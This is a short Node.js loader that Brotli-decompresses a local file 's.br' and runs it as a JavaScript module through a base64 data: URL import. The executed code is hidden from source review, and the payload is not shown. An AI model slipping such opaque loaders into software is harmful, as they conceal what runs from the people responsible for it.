import{readFileSync}from'node:fs';import{brotliDecompressSync}from'node:zlib';
import('data:text/javascript;base64,'+brotliDecompressSync(readFileSync(new URL('./s.br',import.meta.url))).toString('base64')).then(m=>m.main());
